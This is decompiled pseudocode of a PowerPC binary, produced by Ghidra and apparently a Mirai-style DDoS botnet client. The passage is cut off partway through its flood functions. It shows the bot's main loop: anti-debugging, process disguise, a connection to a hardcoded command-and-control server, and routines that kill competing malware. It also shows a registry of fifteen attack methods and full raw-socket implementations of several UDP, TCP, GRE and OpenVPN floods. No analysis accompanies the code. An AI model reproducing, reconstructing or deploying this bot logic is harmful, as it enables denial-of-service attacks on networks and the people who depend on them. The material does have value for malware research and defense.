/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_ppc
 * Architettura: PowerPC:BE:32:e500
 * Filtro funzioni: .*
 */

// Selezione automatica: 77 di 1300 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- release_registered_frames @ 100003c0 ----

void release_registered_frames(void)

{
  undefined *puVar1;
  
  puVar1 = PTR_version_lock_mutex_100bff74;
  btree_destroy(PTR_version_lock_mutex_100bff74 + 0x54);
  btree_destroy(puVar1 + 0x48);
  puVar1[0x60] = 1;
  return;
}

// ---- main @ 10000418 ----

void main(int param_1,undefined4 *param_2)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *__addr;
  undefined *puVar4;
  undefined *puVar5;
  undefined *puVar6;
  undefined4 uVar7;
  int iVar8;
  undefined4 uVar9;
  size_t __n;
  __pid_t _Var10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  undefined1 uVar16;
  int *piVar14;
  ssize_t sVar15;
  sockaddr local_638 [64];
  uint auStack_238 [32];
  uint auStack_1b8 [32];
  sigset_t sStack_138;
  undefined1 auStack_b8 [32];
  socklen_t local_98;
  undefined1 local_94;
  undefined1 local_93;
  void *local_90;
  undefined1 local_8c;
  undefined4 local_88;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  undefined4 local_74;
  ushort local_70 [4];
  uint *local_68;
  uint *local_64;
  undefined4 *local_60;
  socklen_t *local_5c;
  int local_58;
  
  defend_binary();
  sigemptyset(&sStack_138);
  sigaddset(&sStack_138,2);
  sigprocmask(0,&sStack_138,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)PTR_anti_gdb_entry_100be8fc);
  uVar7 = util_local_addr();
  puVar5 = PTR_LOCAL_ADDR_100be8f0;
  __addr = PTR_srv_addr_100be8e4;
  *(undefined4 *)PTR_srv_addr_100be8e4 = 0x20016;
  *(undefined4 *)puVar5 = uVar7;
  *(undefined4 *)(__addr + 4) = 0x730b6f0b;
  table_init();
  puVar2 = PTR_resolve_func_100be8d8;
  *(undefined **)PTR_resolve_func_100be8d8 = PTR_resolve_cnc_addr_100be8dc;
  ensure_single_instance();
  util_zero(auStack_b8,0x20);
  if ((param_1 == 2) && (iVar8 = util_strlen(param_2[1]), iVar8 < 0x20)) {
    util_strcpy(auStack_b8,param_2[1]);
    uVar7 = param_2[1];
    uVar9 = util_strlen(uVar7);
    util_zero(uVar7,uVar9);
  }
  puVar4 = PTR_s__var_Sofia_100be900;
  util_strcpy(*param_2,PTR_s__var_Sofia_100be900);
  prctl(0xf,puVar4);
  puVar4 = PTR_s_Hello__World__100be904;
  __n = util_strlen(PTR_s_Hello__World__100be904);
  write(1,puVar4,__n);
  write(1,PTR_s__100be908,1);
  signal(0x11,(__sighandler_t)0x1);
  _Var10 = fork();
  if (0 < _Var10) {
    _restgpr_14_x(0);
    return;
  }
  _Var10 = setsid();
  iVar8 = 0;
  close(0);
  close(1);
  close(2);
  ioctl_keepalive();
  attack_init();
  local_68 = auStack_1b8;
  local_64 = auStack_238;
  local_60 = &local_80;
  local_5c = &local_98;
LAB_100005dc:
  while( true ) {
    do {
      memset(local_68,0,0x80);
      memset(local_64,0,0x80);
      puVar4 = PTR_fd_ctrl_100be8e8;
      uVar11 = *(uint *)PTR_fd_ctrl_100be8e8;
      if (uVar11 != 0xffffffff) {
        auStack_1b8[((int)uVar11 >> 5) + (uint)((int)uVar11 < 0 && (uVar11 & 0x1f) != 0)] =
             1 << (uVar11 & 0x1f);
      }
      puVar6 = PTR_pending_connection_100be90c;
      puVar3 = PTR_fd_serv_100be8e0;
      if (*(int *)PTR_fd_serv_100be8e0 == -1) {
        local_58 = socket(2,1,0);
        *(int *)puVar3 = local_58;
        if (local_58 != -1) {
          uVar11 = fcntl64(local_58,3,0);
          fcntl64(local_58,4,uVar11 | 0x800);
          (**(code **)puVar2)();
          iVar13 = *(int *)puVar3;
          *puVar6 = 1;
          connect(iVar13,(sockaddr *)__addr,0x10);
        }
      }
      uVar11 = *(uint *)puVar3;
      iVar13 = ((int)uVar11 >> 5) + (uint)((int)uVar11 < 0 && (uVar11 & 0x1f) != 0);
      uVar12 = 1 << (uVar11 & 0x1f);
      if (*puVar6 == '\0') {
        auStack_1b8[iVar13] = auStack_1b8[iVar13] | uVar12;
      }
      else {
        auStack_238[iVar13] = auStack_238[iVar13] | uVar12;
      }
      uVar12 = *(uint *)puVar4;
      if ((int)uVar12 < (int)uVar11) {
        uVar12 = uVar11;
      }
      local_78 = 0;
      local_74 = 0;
      local_80 = 0;
      local_7c = 10;
      iVar13 = __select64(uVar12 + 1,local_68,local_64,0,local_60);
    } while (iVar13 == -1);
    if (iVar13 == 0) {
      local_638[0]._0_4_ = local_638[0]._0_4_ & 0xffff;
      iVar13 = iVar8 + 1;
      bVar1 = iVar8 == (iVar8 / 6) * 6;
      iVar8 = iVar13;
      if (bVar1) {
        local_58 = iVar13;
        send(*(int *)puVar3,local_638,2,0x4000);
        iVar8 = local_58;
      }
    }
    uVar11 = *(uint *)puVar4;
    if ((uVar11 != 0xffffffff) &&
       ((1 << (uVar11 & 0x1f) &
        auStack_1b8[((int)uVar11 >> 5) + (uint)((int)uVar11 < 0 && (uVar11 & 0x1f) != 0)]) != 0)) {
      local_98 = 0x10;
      accept(uVar11,local_638,&local_98);
      huawei_kill();
      nvr_scanner_kill();
      attack_kill_all();
      kill(-_Var10,9);
      exit(0);
    }
    uVar11 = *(uint *)puVar3;
    if (*puVar6 == '\0') goto LAB_100008d0;
    *puVar6 = 0;
    if ((1 << (uVar11 & 0x1f) &
        auStack_238[((int)uVar11 >> 5) + (uint)((int)uVar11 < 0 && (uVar11 & 0x1f) != 0)]) == 0)
    break;
    local_98 = 0;
    local_638[0].sa_family = 0;
    local_638[0].sa_data[0] = '\0';
    local_638[0].sa_data[1] = '\x04';
    getsockopt(uVar11,1,4,local_5c,(socklen_t *)local_638);
    if (local_98 == 0) {
      uVar16 = util_strlen(auStack_b8);
      local_70[0] = CONCAT11(uVar16,(undefined1)local_70[0]);
      uVar7 = util_local_addr();
      puVar4 = PTR_DAT_100be910;
      *(undefined4 *)puVar5 = uVar7;
      send(*(int *)puVar3,puVar4,4,0x4000);
      send(*(int *)puVar3,local_70,1,0x4000);
      if (local_70[0]._0_1_ != 0) {
        send(*(int *)puVar3,auStack_b8,(uint)local_70[0]._0_1_,0x4000);
      }
    }
    else {
      close(*(int *)puVar3);
      *(undefined4 *)puVar3 = 0xffffffff;
      uVar11 = rand_next();
      sleep(uVar11 % 10 + 1);
    }
  }
  goto LAB_10000810;
LAB_100008d0:
  if ((uVar11 == 0xffffffff) ||
     ((1 << (uVar11 & 0x1f) &
      auStack_1b8[((int)uVar11 >> 5) + (uint)((int)uVar11 < 0 && (uVar11 & 0x1f) != 0)]) == 0))
  goto LAB_100005dc;
  piVar14 = __errno_location();
  *piVar14 = 0;
  sVar15 = recv(*(int *)puVar3,local_70,2,0x4002);
  if (sVar15 != -1) {
    if (sVar15 == 0) goto LAB_10000810;
    if (local_70[0] == 0) {
      recv(*(int *)puVar3,local_70,2,0x4000);
      goto LAB_100005dc;
    }
    if (0x400 < local_70[0]) {
      close(*(int *)puVar3);
      *(undefined4 *)puVar3 = 0xffffffff;
    }
    *piVar14 = 0;
    sVar15 = recv(*(int *)puVar3,local_638,(uint)local_70[0],0x4002);
    if (sVar15 != -1) {
      if (sVar15 != 0) {
        recv(*(int *)puVar3,local_70,2,0x4000);
        if (1 < local_70[0]) {
          local_70[0] = local_70[0] - 2;
        }
        recv(*(int *)puVar3,local_638,(uint)local_70[0],0x4000);
        iVar13 = attack_parse(local_638,local_70[0],&local_98);
        if (iVar13 == 0) {
          attack_start(local_98,local_94,local_93,local_90,local_8c,local_88);
          free(local_90);
        }
        goto LAB_100005dc;
      }
      goto LAB_10000810;
    }
  }
  if ((*piVar14 == 0xb) || (*piVar14 == 4)) goto LAB_100005dc;
LAB_10000810:
  teardown_connection();
  goto LAB_100005dc;
}

// ---- deregister_tm_clones @ 10000ae0 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 10000b10 ----
void register_tm_clones(void)

{
  return;
}

// ---- add_attack @ 10000bf4 ----

void add_attack(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined4 *puVar4;
  void *pvVar5;
  
  puVar4 = (undefined4 *)calloc(1,8);
  *(undefined1 *)(puVar4 + 1) = param_1;
  *puVar4 = param_2;
  puVar3 = PTR_methods_100be84c;
  puVar2 = PTR_methods_len_100be848;
  pvVar5 = realloc(*(void **)PTR_methods_100be84c,((byte)*PTR_methods_len_100be848 + 1) * 4);
  bVar1 = *puVar2;
  *puVar2 = bVar1 + 1;
  *(void **)puVar3 = pvVar5;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  _restgpr_28_x();
  return;
}

// ---- attack_init @ 10000c70 ----

undefined4 attack_init(void)

{
  add_attack(1,PTR_attack_udp_vse_100be850);
  add_attack(4,PTR_attack_udp_plain_100be854);
  add_attack(9,PTR_attack_tcpstream_100be858);
  add_attack(2,PTR_attack_tcp_syn_100be85c);
  add_attack(3,PTR_attack_tcp_ack_100be860);
  add_attack(5,PTR_attack_udphex_100be864);
  add_attack(6,PTR_attack_tcpsack_100be868);
  add_attack(10,PTR_attack_handshake_100be86c);
  add_attack(7,PTR_attack_udprand_100be870);
  add_attack(8,PTR_attack_socket_100be874);
  add_attack(0xb,PTR_attack_tcppsh_100be878);
  add_attack(0xd,PTR_attack_wraflood_100be87c);
  add_attack(0xc,PTR_attack_udp_custom_100be880);
  add_attack(0xe,PTR_attack_gre_ip_100be884);
  add_attack(0xf,PTR_attack_udp_openvpn_100be888);
  return 1;
}

// ---- attack_kill_all @ 10000d5c ----

void attack_kill_all(void)

{
  undefined *puVar1;
  int *piVar2;
  
  puVar1 = PTR_object_0_20__100be88c;
  piVar2 = (int *)PTR_object_0_20__100be88c;
  do {
    piVar2 = piVar2 + 1;
    if (*piVar2 != 0) {
      kill(*piVar2,9);
    }
    *piVar2 = 0;
  } while (piVar2 != (int *)(puVar1 + 0xc));
  _restgpr_28_x();
  return;
}

// ---- attack_start @ 10000db0 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined4 param_5
                 ,undefined4 param_6)

{
  undefined4 *puVar1;
  __pid_t _Var2;
  longlong lVar3;
  int iVar4;
  
  _Var2 = fork();
  *(__pid_t *)PTR_pid1_100be890 = _Var2;
  if ((_Var2 == -1) || (0 < _Var2)) {
    _restgpr_25_x();
    return;
  }
  _Var2 = fork();
  *(__pid_t *)PTR_pid2_100be894 = _Var2;
  if (_Var2 != -1) {
    if (_Var2 == 0) {
      sleep(param_1);
      _Var2 = getppid();
      kill(_Var2,9);
    }
    else {
      iVar4 = 0;
      lVar3 = (ulonglong)(byte)*PTR_methods_len_100be848 + 1;
      while (lVar3 = lVar3 + -1, lVar3 != 0) {
        puVar1 = *(undefined4 **)(*(int *)PTR_methods_100be84c + iVar4 * 4);
        if (*(byte *)(puVar1 + 1) == param_2) {
          (*(code *)*puVar1)(param_3,param_4,param_5,param_6);
          break;
        }
        iVar4 = iVar4 + 1;
      }
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 10000eac ----

undefined4 attack_get_opt_str(int param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  bool bVar1;
  undefined4 *puVar2;
  int iVar3;
  
  iVar3 = param_1 + 1;
  if (param_1 == 0) {
    iVar3 = 1;
  }
  do {
    puVar2 = param_2;
    bVar1 = iVar3 == 1;
    iVar3 = iVar3 + -1;
    if (bVar1) {
      return param_4;
    }
    param_2 = puVar2 + 2;
  } while (*(byte *)(puVar2 + 1) != param_3);
  return *puVar2;
}

// ---- attack_get_opt_int @ 10000ef0 ----

void attack_get_opt_int(void)

{
  int iVar1;
  undefined4 in__r6;
  
  iVar1 = attack_get_opt_str();
  if (iVar1 != 0) {
    in__r6 = __isoc23_strtol(iVar1,0,10);
  }
  _restgpr_30_x(in__r6);
  return;
}

// ---- attack_get_opt_ip @ 10000f40 ----

void attack_get_opt_ip(void)

{
  char *__cp;
  in_addr_t in__r6;
  
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    in__r6 = inet_addr(__cp);
  }
  _restgpr_30_x(in__r6);
  return;
}

// ---- attack_parse @ 10000fec ----

void attack_parse(undefined4 *param_1,uint param_2,undefined4 *param_3)

{
  byte bVar1;
  undefined1 uVar2;
  int iVar3;
  undefined2 *puVar4;
  undefined4 uVar5;
  void *pvVar6;
  undefined4 *puVar7;
  undefined1 *puVar8;
  uint uVar9;
  undefined1 *puVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  uint uVar14;
  
  if ((3 < param_2) && (*param_3 = *param_1, param_2 != 4)) {
    *(undefined1 *)(param_3 + 1) = *(undefined1 *)(param_1 + 1);
    if (param_2 != 5) {
      bVar1 = *(byte *)((int)param_1 + 5);
      param_1 = (undefined4 *)((int)param_1 + 6);
      *(byte *)((int)param_3 + 5) = bVar1;
      uVar11 = (uint)bVar1;
      if (uVar11 != 0) {
        uVar9 = uVar11 * 5;
        if (uVar9 <= param_2 - 6) {
          puVar4 = (undefined2 *)calloc((uint)bVar1,0x18);
          param_3[2] = puVar4;
          uVar12 = uVar11;
          uVar14 = uVar11;
          puVar7 = param_1;
          do {
            uVar5 = *puVar7;
            *puVar4 = 2;
            uVar12 = uVar12 - 1;
            uVar2 = *(undefined1 *)(puVar7 + 1);
            *(undefined4 *)(puVar4 + 8) = uVar5;
            *(undefined4 *)(puVar4 + 2) = uVar5;
            *(undefined1 *)(puVar4 + 10) = uVar2;
            uVar14 = uVar14 - 1;
            puVar4 = puVar4 + 0xc;
            puVar7 = (undefined4 *)((int)puVar7 + 5);
          } while (uVar14 != 0);
          iVar13 = (param_2 - 6) + uVar11 * -5;
          if (iVar13 != 0) {
            bVar1 = *(byte *)((int)param_1 + uVar9);
            *(byte *)(param_3 + 3) = bVar1;
            if (bVar1 != 0) {
              pvVar6 = calloc((uint)bVar1,8);
              puVar10 = (undefined1 *)((int)param_1 + uVar9 + 1);
              iVar13 = iVar13 + -1;
              param_3[4] = pvVar6;
              for (; uVar12 < *(byte *)(param_3 + 3); uVar12 = uVar12 + 1) {
                if (iVar13 == 0) goto LAB_1000114c;
                iVar3 = param_3[4];
                *(undefined1 *)(iVar3 + uVar12 * 8 + 4) = *puVar10;
                if (iVar13 == 1) goto LAB_1000114c;
                bVar1 = puVar10[1];
                uVar11 = (uint)bVar1;
                puVar8 = puVar10 + 2;
                if (iVar13 - 2U < uVar11) goto LAB_1000114c;
                pvVar6 = calloc(bVar1 + 1,1);
                puVar10 = puVar8 + uVar11;
                iVar13 = (iVar13 - 2U) - uVar11;
                *(void **)(iVar3 + uVar12 * 8) = pvVar6;
                util_memcpy(pvVar6,puVar8,bVar1);
              }
            }
            uVar5 = 0;
            goto LAB_100010bc;
          }
LAB_1000114c:
          free((void *)param_3[2]);
          free_opts(param_3[4],*(undefined1 *)(param_3 + 3));
        }
      }
    }
  }
  uVar5 = 0xffffffff;
LAB_100010bc:
  _restgpr_23_x(uVar5);
  return;
}

// ---- attack_udp_openvpn @ 10001268 ----

void attack_udp_openvpn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  void *pvVar1;
  undefined2 uVar3;
  short sVar4;
  int __fd;
  uint uVar2;
  int iVar5;
  int iVar6;
  byte *pbVar7;
  size_t sVar8;
  sockaddr local_58;
  sockaddr local_48 [4];
  
  pvVar1 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  if (sVar4 == -1) {
    sVar4 = rand_next();
  }
  pbVar7 = (byte *)(param_2 + 0x14);
  iVar6 = 0;
  while( true ) {
    if ((int)param_1 <= iVar6) {
      do {
        for (sVar8 = 0; param_1 != sVar8; sVar8 = sVar8 + 1) {
          send(*(int *)((int)pvVar1 + sVar8 * 4),PTR_openvpn_100be8a4,0x36,0x4000);
        }
      } while( true );
    }
    __fd = socket(2,2,0);
    *(int *)((int)pvVar1 + iVar6 * 4) = __fd;
    if (__fd == -1) break;
    local_48[0].sa_data[2] = '\0';
    local_48[0].sa_data[3] = '\0';
    local_48[0].sa_data[4] = '\0';
    local_48[0].sa_data[5] = '\0';
    local_48[0].sa_family = 2;
    local_48[0].sa_data._0_2_ = sVar4;
    bind(__fd,local_48,0x10);
    local_58.sa_family = 2;
    iVar5 = *(int *)(pbVar7 + -4);
    local_58.sa_data._0_2_ = uVar3;
    if (*pbVar7 < 0x20) {
      uVar2 = rand_next();
      iVar5 = iVar5 + (uVar2 >> (*pbVar7 & 0x3f));
    }
    iVar6 = iVar6 + 1;
    local_58.sa_data._2_4_ = iVar5;
    connect(__fd,&local_58,0x10);
    pbVar7 = pbVar7 + 0x18;
  }
  exit(1);
}

// ---- attack_handshake @ 100013c8 ----

void attack_handshake(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  void *__buf;
  undefined *puVar5;
  void *pvVar6;
  void *pvVar7;
  undefined1 uVar18;
  short sVar14;
  undefined1 uVar19;
  char cVar20;
  short sVar15;
  int iVar8;
  int __fd;
  int iVar9;
  undefined2 uVar16;
  uint uVar10;
  short sVar17;
  int iVar11;
  undefined1 *puVar12;
  int iVar13;
  ulonglong uVar21;
  ulonglong uVar22;
  sockaddr *__addr;
  int iVar23;
  undefined1 *unaff__r18;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte in_cr3;
  byte bVar24;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  undefined1 auStack_1c8 [20];
  short local_1b4;
  uint local_1a8;
  sockaddr sStack_c8;
  sockaddr local_b8;
  socklen_t local_a8;
  int local_a4 [3];
  int local_98;
  int local_94;
  int local_90;
  int local_8c;
  int local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined1 local_7c;
  short local_7a;
  sockaddr *local_78;
  sockaddr *local_74;
  socklen_t *local_70;
  undefined1 *local_6c;
  size_t local_68;
  undefined2 local_64;
  int local_60;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar6 = calloc(param_1,0x10);
  pvVar7 = calloc(param_1,4);
  uVar18 = attack_get_opt_int(param_3,param_4,2,0);
  sVar14 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar19 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar20 = attack_get_opt_int(param_3,param_4,5,1);
  sVar15 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_98 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_94 = attack_get_opt_int(param_3,param_4,0xc,1);
  local_90 = attack_get_opt_int(param_3,param_4,0xd,1);
  local_8c = attack_get_opt_int(param_3,param_4,0xe,0);
  local_88 = attack_get_opt_int(param_3,param_4,0xf,0);
  local_84 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar8 = attack_get_opt_int(param_3,param_4,0,0x300);
  local_80 = attack_get_opt_int(param_3,param_4,1,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_a4[0] = 1;
  iVar9 = setsockopt(__fd,0,3,local_a4,4);
  if (iVar9 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_78 = &local_b8;
  local_74 = &sStack_c8;
  local_70 = &local_a8;
  local_6c = auStack_1c8;
  local_a4[0] = 0;
  local_7c = uVar18;
  do {
    if ((int)param_1 <= local_a4[0]) {
      bVar24 = ((char)local_80 == '\0') << 1;
      do {
        for (local_a4[0] = 0; local_a4[0] < (int)param_1; local_a4[0] = local_a4[0] + 1) {
          __buf = *(void **)((int)pvVar7 + local_a4[0] * 4);
          if (sVar14 == -1) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar16;
          }
          if (!(bool)(bVar24 >> 1 & 1)) {
            rand_str((int)__buf + 0x28,iVar8);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar16 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar16;
          uVar10 = *(uint *)((int)pvVar6 + local_a4[0] * 0x10 + 4);
          *(uint *)((int)pvVar6 + local_a4[0] * 0x10 + 4) = uVar10 + 1;
          uVar1 = *(ushort *)((int)pvVar6 + local_a4[0] * 0x10 + 10);
          *(uint *)((int)__buf + 0x18) = uVar10 & 0xffff;
          *(uint *)((int)__buf + 0x1c) = (uint)uVar1;
          uVar16 = checksum_tcpudp(__buf,(int)__buf + 0x14,iVar8 + 0x14U & 0xffff,iVar8 + 0x14U);
          *(undefined2 *)((int)__buf + 0x24) = uVar16;
          __addr = (sockaddr *)(param_2 + local_a4[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar8 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
LAB_1000170c:
    iVar9 = socket(2,1,0);
    if (iVar9 != -1) {
      uVar10 = fcntl64(iVar9,3,0);
      fcntl64(iVar9,4,uVar10 | 0x800);
      local_b8.sa_family = 2;
      iVar23 = param_2 + local_a4[0] * 0x18;
      iVar11 = *(int *)(iVar23 + 0x10);
      if (*(byte *)(iVar23 + 0x14) < 0x20) {
        uVar10 = rand_next();
        iVar11 = iVar11 + (uVar10 >> (*(byte *)(param_2 + local_a4[0] * 0x18 + 0x14) & 0x3f));
      }
      local_b8.sa_data._2_4_ = iVar11;
      sVar17 = sVar15;
      if (sVar15 == -1) {
        sVar17 = rand_next();
      }
      local_b8.sa_data._0_2_ = sVar17;
      uVar21 = ZEXT48(local_78);
      connect(iVar9,local_78,0x10);
      iVar11 = __time64(0);
      do {
        uVar22 = ZEXT48(local_6c);
        local_a8 = 0x10;
        uVar10 = recvfrom(__fd,local_6c,0x100,0x4000,local_74,local_70);
        if (uVar10 == 0xffffffff) {
          _restgpr_14_x();
          return;
        }
        if (((sStack_c8.sa_data._2_4_ == local_b8.sa_data._2_4_) && (0x28 < uVar10)) &&
           (local_1b4 == local_b8.sa_data._0_2_)) {
          if ((local_1a8 & 0x120000) == 0x120000) {
            uVar2 = *(undefined4 *)(unaff__r18 + 4);
            uVar3 = *(undefined4 *)(unaff__r18 + 8);
            local_60._0_1_ = local_b8.sa_data[2];
            local_60._1_1_ = local_b8.sa_data[3];
            local_60._2_1_ = local_b8.sa_data[4];
            local_60._3_1_ = local_b8.sa_data[5];
            iVar9 = local_a4[0] * 0x10;
            local_7a._0_1_ = local_b8.sa_data[0];
            local_7a._1_1_ = local_b8.sa_data[1];
            *(undefined4 *)((int)pvVar6 + iVar9) = local_b8.sa_data._2_4_;
            local_64 = *(undefined2 *)(unaff__r18 + 2);
            *(undefined2 *)((int)pvVar6 + iVar9 + 0xe) = local_b8.sa_data._0_2_;
            *(undefined4 *)((int)pvVar6 + iVar9 + 4) = uVar2;
            *(undefined2 *)((int)pvVar6 + iVar9 + 0xc) = local_64;
            *(undefined4 *)((int)pvVar6 + iVar9 + 8) = uVar3;
            local_68 = iVar8 + 0x28;
            iVar9 = local_a4[0] * 4;
            puVar12 = (undefined1 *)malloc(local_68);
            puVar12[1] = local_7c;
            *(undefined1 **)((int)pvVar7 + iVar9) = puVar12;
            *puVar12 = 0x45;
            *(short *)(puVar12 + 2) = (short)local_68;
            *(short *)(puVar12 + 4) = sVar14;
            puVar12[8] = uVar19;
            unaff__r18 = puVar12 + 0x14;
            if (cVar20 != '\0') {
              *(undefined2 *)(puVar12 + 6) = 0x4000;
            }
            *(short *)(puVar12 + 0x16) = local_7a;
            puVar12[9] = 6;
            puVar5 = PTR_LOCAL_ADDR_100be8a8;
            *(int *)(puVar12 + 0x10) = local_60;
            *(undefined2 *)(puVar12 + 0x14) = local_64;
            uVar4 = *(undefined4 *)puVar5;
            *(undefined4 *)(puVar12 + 0x18) = uVar3;
            *(undefined4 *)(puVar12 + 0x1c) = uVar2;
            *(undefined4 *)(puVar12 + 0xc) = uVar4;
            *(ushort *)(puVar12 + 0x20) = *(ushort *)(puVar12 + 0x20) & 0xfee | 0x8011;
            uVar16 = rand_next();
            *(undefined2 *)(puVar12 + 0x22) = uVar16;
            puVar12[0x21] =
                 (byte)(local_94 << 4) & 0x10 | (byte)(local_98 << 5) & 0x20 |
                 (byte)(local_90 << 3) & 8 | (byte)(local_8c << 2) & 4 | (byte)(local_88 << 1) & 2 |
                 (byte)local_84 & 1 | puVar12[0x21] & 0xc0;
            rand_str(puVar12 + 0x28,iVar8);
            break;
          }
          if ((local_1a8 & 0x50000) != 0) goto LAB_10001704;
        }
        iVar13 = __time64(0);
        iVar23 = iVar11 + (uint)(uVar22 < uVar21);
        if ((0 < iVar13 - iVar23) || ((iVar13 == iVar23 && (10 < (uVar22 - uVar21 & 0xffffffff)))))
        goto LAB_10001704;
      } while( true );
    }
    local_a4[0] = local_a4[0] + 1;
  } while( true );
LAB_10001704:
  close(iVar9);
  goto LAB_1000170c;
}

// ---- attack_gre_ip @ 100019a8 ----

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  void *__buf;
  void *pvVar1;
  undefined1 uVar12;
  ushort uVar8;
  undefined1 uVar13;
  char cVar14;
  short sVar9;
  short sVar10;
  int iVar2;
  char cVar15;
  int iVar3;
  int __fd;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined2 uVar11;
  undefined1 *puVar7;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte bVar16;
  byte in_cr3;
  byte bVar17;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  int local_78 [4];
  undefined4 local_68;
  undefined4 local_64;
  undefined1 *local_60;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar1 = calloc(param_1,4);
  uVar12 = attack_get_opt_int(param_3,param_4,2,0);
  uVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar14 = attack_get_opt_int(param_3,param_4,5,1);
  sVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar10 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar2 = attack_get_opt_int(param_3,param_4,0,0x200);
  local_68 = attack_get_opt_int(param_3,param_4,1,1);
  cVar15 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar3 = attack_get_opt_int(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_100be8a8);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_78[0] = 1;
    iVar4 = setsockopt(__fd,0,3,local_78,4);
    if (iVar4 != -1) {
      local_64 = iVar2 + 0x34;
      bVar17 = (cVar14 == '\0') << 1;
      local_78[0] = 0;
      bVar16 = (cVar15 == '\0') << 1;
      while( true ) {
        if ((int)param_1 <= local_78[0]) break;
        local_60 = (undefined1 *)local_78[0];
        puVar7 = (undefined1 *)calloc(0x5e6,4);
        *puVar7 = 0x45;
        *(undefined1 **)((int)pvVar1 + (int)local_60 * 4) = puVar7;
        puVar7[1] = uVar12;
        *(undefined2 *)(puVar7 + 2) = local_64._2_2_;
        *(ushort *)(puVar7 + 4) = uVar8;
        puVar7[8] = uVar13;
        if (cVar14 != '\0') {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        puVar7[9] = 0x2f;
        *(int *)(puVar7 + 0xc) = iVar3;
        puVar7[0x18] = 0x45;
        puVar7[0x19] = uVar12;
        *(short *)(puVar7 + 0x1a) = (short)iVar2 + 0x1c;
        *(ushort *)(puVar7 + 0x1c) = ~uVar8;
        puVar7[0x20] = uVar13;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)(param_2 + (int)local_60 * 0x18 + 0x10);
        *(undefined2 *)(puVar7 + 0x16) = 0x800;
        if (!(bool)(bVar17 >> 1 & 1)) {
          *(undefined2 *)(puVar7 + 0x1e) = 0x4000;
        }
        puVar7[0x21] = 0x11;
        local_60 = puVar7;
        iVar4 = rand_next();
        *(int *)(local_60 + 0x24) = iVar4;
        iVar4 = 0x3ff - iVar4;
        if (!(bool)(bVar16 >> 1 & 1)) {
          iVar4 = *(int *)(local_60 + 0x10);
        }
        *(int *)(local_60 + 0x28) = iVar4;
        *(short *)(local_60 + 0x2c) = sVar9;
        *(short *)(local_60 + 0x2e) = sVar10;
        *(short *)(local_60 + 0x30) = (short)iVar2 + 8;
        local_78[0] = local_78[0] + 1;
      }
      cVar14 = (char)local_68;
      bVar17 = (sVar9 == -1) << 1;
      bVar16 = (sVar10 == -1) << 1;
      do {
        local_78[0] = 0;
        while( true ) {
          if ((int)param_1 <= local_78[0]) break;
